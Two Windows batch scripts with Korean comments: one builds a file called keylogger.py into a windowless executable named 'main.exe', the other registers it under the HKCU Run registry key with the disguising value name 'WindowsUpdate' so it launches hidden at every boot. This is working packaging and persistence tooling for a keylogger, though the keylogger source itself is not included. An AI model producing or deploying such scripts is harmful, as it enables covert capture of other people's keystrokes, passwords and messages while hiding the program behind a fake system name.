REM ============================================================
REM build.bat - 빌드 전용
REM ============================================================
@echo off
chcp 65001 >nul
cls
echo.
echo ============================================================
echo   PyInstaller 빌드
echo ============================================================
echo.

REM PyInstaller 설치 확인
python -m pip show pyinstaller >nul 2>&1
if %errorlevel% neq 0 (
    echo PyInstaller 설치 중...
    python -m pip install pyinstaller
    echo.
)

REM 이전 빌드 삭제
if exist "dist" rmdir /s /q dist
if exist "build" rmdir /s /q build
if exist "*.spec" del /q *.spec

REM 빌드
echo 빌드 중...
python -m PyInstaller --onedir --noconsole --optimize 2 --name="main" --clean keylogger.py

echo.
if %errorlevel% equ 0 (
    echo ✅ 완료: dist\main\main.exe
    echo.
    pause
    explorer dist\main
) else (
    echo ❌ 빌드 실패
    pause
)


REM ============================================================
REM install.bat - 등록 전용
REM ============================================================
@echo off
chcp 65001 >nul
cls
echo.
echo ============================================================
echo   레지스트리 등록
echo ============================================================
echo.

REM main.exe 찾기 (현재 폴더 또는 dist\main)
set EXE_PATH=%~dp0main.exe
if not exist "%EXE_PATH%" set EXE_PATH=%~dp0dist\main\main.exe

if not exist "%EXE_PATH%" (
    echo ❌ main.exe를 찾을 수 없습니다!
    echo.
    pause
    exit /b 1
)

echo 📁 경로: %EXE_PATH%
echo.
echo 1. 등록 (자동 실행 켜기)
echo 2. 제거 (자동 실행 끄기)
echo 3. 지금 실행
echo.
set /p choice="선택: "

if "%choice%"=="1" (
    reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "\"%EXE_PATH%\"" /f >nul
    echo ✅ 등록 완료! 다음 부팅부터 자동 실행됩니다.
) else if "%choice%"=="2" (
    reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /f >nul 2>&1
    echo ✅ 제거 완료!
) else if "%choice%"=="3" (
    start "" "%EXE_PATH%"
    echo ✅ 실행됨
)

echo.
pause